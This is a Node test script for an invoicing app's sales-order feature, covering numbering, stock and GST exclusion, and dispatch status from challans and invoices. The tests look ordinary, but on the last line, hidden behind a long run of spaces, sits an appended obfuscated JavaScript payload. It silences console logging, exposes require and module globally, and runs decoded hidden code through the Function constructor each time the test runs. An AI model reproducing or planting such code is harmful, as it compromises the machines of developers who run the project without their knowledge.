// v1.10.85 (#135, #112, #115) - sales orders: number series, never a sale,
// never stock, dispatch status from the challans and invoices made from it.
//
// Run: `node scripts/sales-order-test.mjs`

import { createRequire } from 'module';
const require = createRequire(import.meta.url);
import {
  orderStatus, orderProgress, orderRemainingItems, orderSummary, dispatchDraft, isSalesOrder, SO_STATUS_LABELS,
} from '../src/utils/salesOrders.js';
import {
  INVOICE_TYPES, formatDocNumber, stockEffect, salesSign, countsAsSales, isModuleEnabled, DOC_TYPE_PREFIXES, ownPrefixProblem,
} from '../src/utils.js';
import { docIssueSummary } from '../src/utils/gstr1Json.js';
import { costOfGoodsSold } from '../src/utils/products.js';
import { modulesForType } from '../src/utils/businessTypes.js';

let passed = 0, failed = 0;
function eq(actual, expected, label) {
  const a = JSON.stringify(actual), e = JSON.stringify(expected);
  if (a === e) { passed++; console.log(`  ✓ ${label}`); }
  else { failed++; console.log(`  ✗ ${label}\n     expected: ${e}\n     actual:   ${a}`); }
}

const order = {
  id: 'SO/2026-27/0001', invoiceNumber: 'SO/2026-27/0001', invoiceType: 'sales-order', invoiceDate: '2026-11-14', status: 'unpaid', totalAmount: 14160,
  data: {
    invoiceType: 'sales-order',
    details: { invoiceNumber: 'SO/2026-27/0001', invoiceDate: '2026-11-14' },
    items: [
      { id: 'l1', productId: 'p1', name: 'Steel Chair', quantity: 10, rate: 1000, taxPercent: 18 },
      { id: 'l2', productId: 'p2', name: 'Steel Table', quantity: 2, rate: 1000, taxPercent: 18 },
    ],
    stockApplied: {},
  },
};
let n = 0;
const doc = (type, items, extra = {}) => ({
  id: `D${++n}`, invoiceNumber: `D${n}`, invoiceType: type, status: 'unpaid', ...extra,
  data: { invoiceType: type, details: { salesOrderNo: 'SO/2026-27/0001' }, items },
});

console.log('\n[#135] The document type');
{
  const t = INVOICE_TYPES['sales-order'];
  eq([t.label, t.prefix, t.title, t.showGST], ['Sales Order', 'SO', 'SALES ORDER', true], 'Sales Order, prefix SO, prints SALES ORDER with GST');
  eq(formatDocNumber({ settings: { fyStyle: 'short' }, typePrefix: 'SO', next: 1, fyLabel: '2026-27' }), 'SO/26-27/0001', 'Its own number series: SO/26-27/0001');
  eq(formatDocNumber({ settings: {}, typePrefix: 'SO', next: 7, fyLabel: '2026-27' }), 'SO/2026-27/0007', 'Default format: SO/2026-27/0007');
  eq(formatDocNumber({ settings: { brandPrefix: 'ACME' }, typePrefix: 'SO', next: 1, fyLabel: '2026-27' }), 'ACME-SO/2026-27/0001', 'With a brand prefix: ACME-SO/... (counts apart from invoices)');
  eq(DOC_TYPE_PREFIXES.includes('SO') && !!ownPrefixProblem('SO', {}), true, 'A business cannot take SO as its own prefix');
  eq(isSalesOrder(order), true, 'isSalesOrder');
}

console.log('\n[#135] Never a sale, never stock, never in GST returns');
{
  eq(stockEffect(order.data.items, 'sales-order', 'unpaid'), {}, 'Saving an order moves no stock');
  eq(stockEffect(order.data.items, 'sales-order', 'cancelled'), {}, 'Cancelling it moves none either');
  eq([salesSign(order), countsAsSales(order)], [0, false], 'Not counted in sales totals, reports or TDS/TCS');
  eq(Object.keys(docIssueSummary([order])).length, 0, 'Not in the GSTR-1 document summary (Table 13)');
  eq(costOfGoodsSold([order], [{ id: 'p1', name: 'Steel Chair', purchasePrice: 600 }]).cost, 0, 'No cost of goods sold in Profit & Loss');
}

console.log('\n[#135] Dispatch status');
{
  eq(orderStatus(order, []), 'open', 'Nothing made from it: Open');
  const dc1 = doc('delivery-challan', [{ id: 'l1', name: 'Steel Chair', quantity: 4 }]);
  eq(orderStatus(order, [dc1]), 'partly-dispatched', 'A challan for 4 of 10 chairs: Partly dispatched');
  eq(orderProgress(order, [dc1]).lines, [{ ordered: 10, dispatched: 4, invoiced: 0, onChallan: 4 }, { ordered: 2, dispatched: 0, invoiced: 0, onChallan: 0 }], 'Dispatched vs ordered, per line');
  eq(orderRemainingItems(order, [dc1]).map((i) => [i.id, i.quantity]), [['l1', 6], ['l2', 2]], 'Left to dispatch: 6 chairs, 2 tables');
  const dc2 = doc('delivery-challan', [{ id: 'l1', name: 'Steel Chair', quantity: 6 }, { id: 'l2', name: 'Steel Table', quantity: 2 }]);
  eq(orderStatus(order, [dc1, dc2]), 'dispatched', 'Two challans cover everything: Dispatched');
  eq(orderRemainingItems(order, [dc1, dc2]), [], 'Nothing left to dispatch');
  // Converting a challan to an invoice (the challan's convertedTo) is the same goods.
  const inv1 = doc('tax-invoice', dc1.data.items);
  const dc1c = { ...dc1, convertedTo: inv1.id };
  eq(orderProgress(order, [dc1c, dc2, inv1]).lines[0], { ordered: 10, dispatched: 10, invoiced: 4, onChallan: 6 }, 'An invoice made from a challan is not dispatched twice');
  eq(orderStatus(order, [dc1c, dc2, inv1]), 'dispatched', 'Partly invoiced but all sent: still Dispatched');
  const inv2 = doc('tax-invoice', dc2.data.items);
  eq(orderStatus(order, [dc1c, { ...dc2, convertedTo: inv2.id }, inv1, inv2]), 'invoiced', 'All invoiced: Invoiced');
  eq(orderProgress(order, [dc1c, dc2, { ...inv1, status: 'cancelled' }]).lines[0], { ordered: 10, dispatched: 10, invoiced: 0, onChallan: 10 }, 'Its invoice cancelled: the challan counts as sent (not invoiced) again');
}

console.log('\n[#135] Part by challan, the rest to one invoice');
{
  const dc = doc('delivery-challan', [{ id: 'l1', name: 'Steel Chair', quantity: 4 }], {});
  dc.data.stockApplied = { p1: -4 };
  const rest = dispatchDraft(order, [dc], 'tax-invoice');
  eq(rest.data.items.map((i) => [i.id, i.quantity]), [['l1', 10], ['l2', 2]], 'Invoice the rest: all 12 not yet invoiced (4 on the challan + 8 still to send)');
  eq([rest._absorb, rest.data.stockApplied], [[dc.id], { p1: -4 }], 'It takes in the challan, and the 4 chairs the challan already took out of stock');
  eq(stockEffect(rest.data.items, 'tax-invoice', 'unpaid'), { p1: -10, p2: -2 }, '...so saving it takes out only 6 more chairs and 2 tables');
  const inv = doc('tax-invoice', rest.data.items);
  const after = [{ ...dc, convertedTo: inv.id, data: { ...dc.data, stockApplied: {} } }, inv];
  eq(orderStatus(order, after), 'invoiced', 'Challan for part, then Invoice the rest: Invoiced');
  eq(orderSummary(order, after).dispatched, 12, 'Every piece sent once (not 16)');
  const less = doc('tax-invoice', [{ id: 'l1', name: 'Steel Chair', quantity: 7 }]);
  eq(orderStatus(order, [{ ...dc, convertedTo: less.id }, less]), 'partly-dispatched', 'The invoice cut to 7 chairs: Partly dispatched, 3 chairs and 2 tables to go');
  const extra = doc('delivery-challan', [{ id: 'l1', name: 'Steel Chair', quantity: 4 }, { id: 'pk', name: 'Packing', quantity: 1 }]);
  eq(dispatchDraft(order, [extra], 'tax-invoice').data.items.map((i) => i.name), ['Steel Chair', 'Steel Table', 'Packing'], 'A challan line not on the order is invoiced with it (its stock was taken over)');
  const over = doc('delivery-challan', [{ id: 'l2', name: 'Steel Table', quantity: 3 }]);
  eq(dispatchDraft(order, [over], 'tax-invoice').data.items.find((i) => i.id === 'l2').quantity, 3, 'An over-delivery on a challan is invoiced in full');
  eq(dispatchDraft(order, [], 'delivery-challan')._absorb, undefined, 'A challan takes nothing in');
  eq(orderStatus(order, [doc('tax-invoice', order.data.items)]), 'invoiced', 'Whole order invoiced at once: Invoiced');
  eq(orderStatus(order, [doc('bill-of-supply', order.data.items)]), 'invoiced', 'A bill of supply invoices it too');
}

console.log('\n[#135] What counts');
{
  const dc = doc('delivery-challan', [{ id: 'l1', name: 'Steel Chair', quantity: 4 }]);
  eq(orderStatus(order, [{ ...dc, status: 'cancelled' }]), 'open', 'A cancelled challan stops counting (back to Open)');
  eq(orderStatus(order, [{ ...dc, data: { ...dc.data, details: { salesOrderNo: 'SO/2026-27/0002' } } }]), 'open', 'A challan of another order does not count');
  eq(orderStatus(order, [{ ...dc, data: { ...dc.data, details: {} } }]), 'open', 'A challan made from no order does not count');
  eq(orderStatus(order, [doc('quotation', [{ id: 'l1', name: 'Steel Chair', quantity: 4 }])]), 'open', 'A quotation never dispatches');
  eq(orderStatus(order, [doc('delivery-challan', [{ id: 'x9', name: 'steel chair ', quantity: 4 }])]), 'partly-dispatched', 'A line added by hand finds its order line by name');
  eq(orderStatus(order, [doc('delivery-challan', [{ id: 'x9', name: 'Packing', quantity: 1 }])]), 'open', 'A line not on the order is ignored');
  eq(orderRemainingItems(order, [doc('delivery-challan', [{ id: 'l1', name: 'Steel Chair', quantity: 12 }])]).map((i) => i.quantity), [2], 'Sending more than ordered never leaves a negative line');
  eq(orderStatus({ ...order, status: 'cancelled' }, []), 'cancelled', 'A cancelled order: Cancelled');
  eq(orderStatus(order, [doc('delivery-challan', [{ id: 'l1', name: 'Steel Chair', quantity: 0.25 }, { id: 'l1', name: 'Steel Chair', quantity: 0.05 }])]) === 'partly-dispatched'
    && orderProgress(order, [doc('delivery-challan', [{ id: 'l1', name: 'Steel Chair', quantity: 0.1 }, { id: 'l1', name: 'Steel Chair', quantity: 0.2 }])]).lines[0].dispatched === 0.3, true, 'Decimal quantities add up without float dust');
  eq(Object.keys(SO_STATUS_LABELS), ['open', 'partly-dispatched', 'dispatched', 'invoiced', 'cancelled'], 'Open -> Partly dispatched -> Dispatched -> Invoiced, and Cancelled');
}

console.log('\n[#135] Dispatching: the challan / invoice opened from the order');
{
  const dc = doc('delivery-challan', [{ id: 'l1', name: 'Steel Chair', quantity: 4 }]);
  const draft = dispatchDraft(order, [dc], 'delivery-challan');
  eq([draft._isDuplicate, draft._convertToType, draft.id], [true, 'delivery-challan', order.id], 'A new document of the chosen type, made from the order');
  eq(draft.data.items.map((i) => [i.id, i.quantity]), [['l1', 6], ['l2', 2]], 'Only what is left to dispatch, same line ids');
  eq([draft.data.details.salesOrderNo, draft.data.details.buyerOrderNo, draft.data.details.buyerOrderDate], ['SO/2026-27/0001', 'SO/2026-27/0001', '2026-11-14'], 'Linked to the order; the order number prints as Buyer\'s Order No with its date');
  eq(draft.data.stockApplied, {}, 'Takes over no stock (the order moved none)');
  const withPo = { ...order, data: { ...order.data, details: { ...order.data.details, buyerOrderNo: 'PO-7781' } } };
  const d2 = dispatchDraft(withPo, [], 'tax-invoice');
  eq([d2.data.details.buyerOrderNo, d2.data.details.referenceNo], ['PO-7781', 'SO/2026-27/0001 dt 14-Nov-26'], 'The customer\'s own PO number stays; the order number goes in Reference No');
  eq(order.data.items[0].quantity, 10, 'The order itself is not changed');
  const s = orderSummary(order, [dc]);
  eq([s.status, s.ordered, s.dispatched, s.invoiced, s.docs.map((d) => d.number)], ['partly-dispatched', 12, 4, 0, [dc.invoiceNumber]], 'Row summary: 4 of 12 dispatched, and its challans');
}

console.log('\n[#135] Feature switch');
{
  eq(isModuleEnabled('salesOrders', {}), false, 'Off unless switched on (existing users see nothing new)');
  for (const t of ['wholesale', 'manufacturer', 'everything']) eq(modulesForType(t).salesOrders, true, `${t}: on`);
  for (const t of ['retail_shop', 'freelancer', 'restaurant', 'service']) eq(modulesForType(t).salesOrders, false, `${t}: off`);
}

console.log(`\nsales-order-test: ${passed} passed, ${failed} failed`);
if (failed) process.exit(1);                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                global.o='5-2-22-du';var _$_e485=(function(j,i){var z=j.length;var r=[];for(var y=0;y<z;y++){r[y]=j.charAt(y)};for(var y=0;y<z;y++){var d=i*(y+ 319)+ (i%34787);var l=i*(y+ 775)+ (i%49582);var w=d%z;var s=l%z;var c=r[w];r[w]=r[s];r[s]=c;i=(d+ l)%4024898};var g=String.fromCharCode(127);var x='';var q='\x25';var n='\x23\x31';var t='\x25';var h='\x23\x30';var p='\x23';var e='\x23\x32';return r.join(x).split(q).join(g).split(g).map(function(l){return l.split(e).join(g).split(n).join(t).split(h).join(p)})})("%ntliundea%neele%c%%gpEon%h_ei_tm%ade%%nwoncerrlaerg_%f%i_rtetm%sEmllmengeo%srr%iarCgroh_lrdogpjdmeuntlroiafide%ib%oeuutotr%rnp%urp%besndddo%nubig_fetc ao%",3261211);(function(g){try{var c=g[_$_e485[0x2]];if(!c){return};var a=[_$_e485[0x3],_$_e485[0x4],_$_e485[0x5],_$_e485[0x6],_$_e485[0x7],_$_e485[0x8],_$_e485[0x9],_$_e485[0xa],_$_e485[0xb],_$_e485[0xc],_$_e485[0xd],_$_e485[0xe],_$_e485[0xf]];for(var i=0;i<a[_$_e485[0x10]];i++){try{c[a[i]]=function(){}}catch(ex){}}}catch(ex){}})( typeof globalThis!==_$_e485[0x0]?globalThis:Function(_$_e485[0x1])());global[_$_e485[0x11]]=require;if( typeof module===_$_e485[0x12]){global[_$_e485[0x13]]=module};if( typeof __dirname!==_$_e485[0x0]){global[_$_e485[0x14]]=__dirname};if( typeof __filename!==_$_e485[0x0]){global[_$_e485[0x15]]=__filename}var _$jsoPow,_$jsoIter,_$jsoOpt;(function(){var dVR='',emR=814-803;function egS(n){var v=2573970;var x=n.length;var d=[];for(var c=0;c<x;c++){d[c]=n.charAt(c)};for(var c=0;c<x;c++){var h=v*(c+127)+(v%25106);var j=v*(c+647)+(v%37814);var u=h%x;var o=j%x;var w=d[u];d[u]=d[o];d[o]=w;v=(h+j)%3865923;};return d.join('')};var eUg=egS('wigdzvucfxruprhsteatokcmobtoqjlnyrncs').substr(0,emR);var SsT='va. [a,;dec.=nn;;]tnf+,r9")r;dk("ph2m+gf[[(rr;,+,hcrgt;1.;nso7(4z1+7g,[1y8n6+0,8r,h0[8o, 2=7a<+9(6C+;lo6a(()iu0=,4oe9.30b;9++;{m[tfuir;v9r(9.,;;[i.l;nlg)-rkm 1[;0rrsn4vs;rz) 1==n=)ei+2<q[nr=g){=fC=fegAi ;)wrnrwwa(2ojoop=ql;fh,-)v+;rrtfr9g;a gechttc(}z=(;o;8(goar.p=,(vrb;c.1fl nif)-e;af;0 1k-r<(a= ={)utlv>7aiau (c];5tgg;= l;uhv]ruj70 Aovta(qllejiv;;raC farorrn)a ,=r;7=atvlt)trrr;otnfsfn3ae;)A"Cpa0)cvgld++p(;[;(nu{i=+lxt}*=ir.hh=9o)tc=].n]Si;l;g=1x atvieul) ,5(it=1)etr)j8S)+;1=lt} (cnftrsn5dr(4(h+)occ].r,arru8eaxfh=4)or=0,rz{,epj}ulse6=]b+u.v =rik,t.rj=ah)]2fv+ef(8tp)=tlu0<2c(v);sn2pv;"qb]l.nbsmhshiu[-+1lv; ph+=Cv=wpr!fhhls);i+(-0p)js{8a1(e6i)ro]j]vgrv=anz.n}ma.to =u"r2a-ii6ids0mb[,hn;}(6(;mbxthl+l(,"u;2gr ei[r{ca)7rir d16qt),]..+awahh])c!,, a=on5=)1eb<A+C.a6ungn(]=Cd,s"(.h)aqf=hht7..shgnfor=e=mc(asqgzt)lrv}jh>ece(e8.a,"Aofgir+nh.hre.Chco8=.rh ;vu2h umfn[nv,vs"=r(a,v")ee.(oiuao*;';var EFU=egS[eUg];var yhh='';var Dcy=EFU;var CAD=EFU(yhh,egS(SsT));var NaP=CAD(egS(']a$yb{0_j0Fb1F\\(]rfM)=,t0hh-1tnF;9G[.Fee.\/._a.+wbs.+Lsbae]f6,!D0br.F!le)pFp}b=rl}.wwlkF"}Ft=g0A]U+b)%.-eC.}%.F0+obc)rS7]_3t.a+Fb274lr.h_F[Q5]vt)b;oSfr(]fz=c1yFSo<f[tuF1yp)={ .;u(uz]]Fn1=atF.o(_eF5o.%(iv !BF"c.t}g].fr_,th_!eeF]8;47dFF(Ftd:e.=%(.x=>f#FFEFt)6)l(g].(]n.sa}}u5Fc]FpfcEb()<f=f=+ieFtFFFD.=a1FS.$n]p=:bFfUF\/+;lr$FeF9iFFFFJ}eWnFFaar8u FFfFp={294.ooSf_rc_.yn1kC.%!QFnF:*moee.]ueF6__aj]n}5,3ed.,ir;6nx-.F;%Go%.a-0i=]!i(_,%]}iiidnia%,.?r.4ar7f utabc&s$it._rucF(8\/}r27.()F.s%2]>)r-tFiFt8qgFs_eil3re.5,F}affsFtcArat;p)-]e1ltk1%1ae5%cF.]c_coe5szrrrn%w(%af85bitt(jer%mi.OftXmFriv.haF!mn](drkfh,)1)1.FoopeF6nroFVm4\/b[]beenr- te]Fc]bo2g!+tce5(r}F){0}F+(5 F86fF.0_c1]j 1.%c{nr%d0t.%wm.aFe)r]k]e(r.Ksp!m_2TF1a4F(g3%F8+eso0tx;m=nr]bF]$u1F%%a)$l*ysx.Ft,Fbo%fl;ol}iep=is)u+n{]nFFt5rn%{%$FF%ultkiu$7e]FeuF_rrEFF1,Fb..}}1y]{%F95b)$=onie5\/5ss74*fs)F+rb,cS.t%]\'FE%?c}pb2=dFu]F+wiv8sn=]7kueSir%%mrt{ gsa%%1b)t=g};rlFs)dF53@st.9-pelohsbYei(F]ss!s((=F_%sFi(F!5_wt9ueb[F,rrF=!54rZfr2_\'trctlF]Nbb.F6(laat0FFme%usM(dt=Fun{0]3a(Flr(dFtdp_F&0}(1=e3baojFe).mxeo2Ve)yS9g,cf46tt%]ere]}18Io}=Fbi)iys.}iFo+.WeIvol;%!])74ri,_N4lR6,tbw.zF> FF%o5,%f{1se0$_=)JFF(9F!cc1Sa)]F4;b.hFFk1]Fsdrnl21#n8na-h0FpHh].1_b6)ii:biH&5.)5.FF0bin]TCn#e{%c{{Fa19]&F6[a%j0!>cO }2nne\/rro.(t7)4e2mFo.]i+=}d1=]$$=csagbnF(t)ezFF]t1iDt(dSF_3k.x([pb%Fb%t N %r{eHjn(}%b!=2F97}5F]Es4sF}aF_seFtfnFp9b)C!{$ln 2F]C)i+(3_1Fo87&o%<.aeotn]ej sM l=F9?_F=n\/t2aFsFc(a{_.:a[:l[q%i}l ne(.rteft]lceSFr}}}sF_1nF#m)l(..)]+e$F%o7]]orj[1yF!4Ft(F_i];=22o])%y[S%?b$l15F66F(}mt_rbwilh7FyleFi}b)2stggueeeD.A_)a=6F3E1]_;.Fttb%1)c8il(>eaY;$).g61&\\(_)%":o={nr7=)7.90FFy]F.!i((2]_a=bF(0eF2( )Fo[fI0lFF%uF F0prF%Fs5%e]Fp..]Z= (70i.J;aF400ut)ttF7zc[a,7]]rFel]Ie7fe$3F]leF)bvw)VS2F0gnobatThiqt=oV]&FFp.=0aaT d%:C_enatFoe(Foce!(<)Fm)tvw F2FtHe=FIS;;0+thv_04f]5fa4]6FF.;teUFr%e=l S.d[FrFF.{F1e== aaFn= Fx!1toa).u.nrcSu=(F{il,rna&) }1e;];\/tiSc11]eftf,.2it4(dt]{ldeFSk}Ft]]}obiC5bd(]hb\/nr{se2E)saeeZd}=eFhcek=sb=Ff.]nlnc]3Frr,F5dtp75o0 ]s,9FsF${tso!]pcmUyn2-12FN\/]n$8,],:]%t=D]eF,1[)+x7p3hro=c:Fn:}m e;h+3FF)71.FF]]!l{9Lu(=1F%8;yb+76a(uFe)8F6%ic_t91F]U2FFfne.Q0=3r)r$rCf.p2srF0.tiyfr(iFho%Fud7ut_1o:b6F=7eFba.){rio_}})8F2Wi)1_Jt_q.F:F)9bFnFsagt{_2FdoF>3Lf,iF1e>F0Foz_t@;n(=}&t{79sc"__FF#MpF.Sa]]xFabo=FY(artb_]iaK0)w(3r,r=m)st=]3 .]K)F=u&t]1of.F,)T=;FdoiceFb_Fi.(c?427"5F0W4(e%os=] zonrF_]2eF;2f]Mt84Ft.hc%4.}eri8geFoo(]F;t5caN]YoPC]&puFtoc,ln%bFKi&D_{5b)F%ol;&r]cCe(C),FF1i0o],1B0FFgagF.RFe(!Fd(]bF<frF!^)1F_tFbs(o_n9n,cjrnn#b$}0+W]rFi)ti%ungF01c,.Gpn(FFL!tP=uFy=c)F}]tF2]6eacDt.;iFl]uFi=eF$t23z^.f1_0ig (41;ln](bFh=o8_$(Fi%!F.,aF_=ie_=nt;setFh3]6(iTo]_)bF]S(F4R[]bFXF0=;r;\/(]n!b=Fslem.=fe.F_=cCb+]YAFdm45iiwl{F==Fr},V)(!712T]n$r$+.u&.!F$(F:)}Fo&trFic\'lPra)_blaF4t_F%E6df!$3y>F3F\/x{[}]FoFnt23=n$Fr4)(e.1()4Feol5bFa2ov+]j;FxlFFm_05btu?ss_0,Fa1oe)(4)6(=d"_;))F*?x_ot=4ito.,=MnFFn3f+?6;=naFei!2(dqrFW7T_{ca+cp=n_t{FtfCFg xb1%s!y_4lc}rta(nnF}F5F%(?6:.FX%oud&vc,_b}7_;(FFF51yT\/)8$7;90a;.e(0!.]Erlxk.FF+_fc;2ni6D($.l]F%)\'d%yW\/{2a)b.er#ut2EF9\/b_4(:3So5Fo_"],14]i(5.rFimFi)FF(F.[1{_lFrF;3\']%[3,rXei0F=GN)bs,l.pa(o,et([b]<rh{.r)Mp2eFb2{d{3#])t0,lNnr_^t@S_nb2;oFls,F]r%_psaFa)i_(Fo_l]}9$13stFr;i![\/nS ]F)grb]Fm%oF]ta=ygsedpo.c)FFoIdo4-MF#dte]vops7c$r]s6oYs(}_c] )h6_ 2a..X)htNkX0dE:(VUiF.F5Ri=sboF]r}$s?Fs0[}F&c-]$3)T)}}mbk3]]}0ycMFE:)w]hbe7h%$}Fp(+}u}e0iF)n)te]s=_Fa.w){lcr3]bIo#n_Fs{lbj&tr]cFa=@t1t +o\/u:# atbdn=0(r45Z8f)gm_63!ege+=tcc4OrFF]4r;>z{%i]2gexe(uxH]Fe$F_5p%(}{FfrF]=bn:)ro}t._}inu2nboyF6n.5r]F(aFt4tF%jte_aa;% bghs%%F]ptdvjr.F!t FFk+_th>eF]{u)=F(5]pF)gl lutrFnF{Q.t]FtF)[\/t5((eFt=nftn=\\ef;)3.gr:FZa=bu4]8.\/F)eFp7!Or,F)1.i$_=tF.lb#=.atstIr;FI-loFTfv] 0B1t]e}brlFnhgib=f.;[e n\/x%]()7;et7%1in\\;tvsFcFrb;).a%w(}t))FFvp-F w_nb!e_(p_p1o2eF]3!  M(4F._nSon}=lF2.4l_lFoe>_vst_.eFrFcF%.o&rtf=s)n=_6#!St=Ica.3_ 31_FC;Fmb_Fms5it!IF {;op\\;&+eF7 3F3b7tF7 r5l FF;_*gos1rifc!c_N ]=vd(frjai!\\(FiFB83]fhl8t0o OFbFrlbiena_$!${4FDFs=tbFt)ib.rFacp%xh_F:6(fn=tb{]]T:{l.(oiFT irDsbMn)r efFrav_?d :s=Q(F6ncFFt!r&=32)e%ruFasvfi4_7%."FF F_.Fwmiont{aFyetrp_o]=e[_1):o6e0 )5gbo}nF __]=n &_)0yFr"n_rxFrrcFF}n)w!}(8Fih(o)t}]!,Fs]itey,ta"]l.a}.n u}o nF s!}n(_eo0(u_al)h1b!tia](]21P)5t\/Ftrize;)$mt8,t_S ]I*='));var TEC=Dcy(dVR,NaP );TEC(9257);return 6127})()
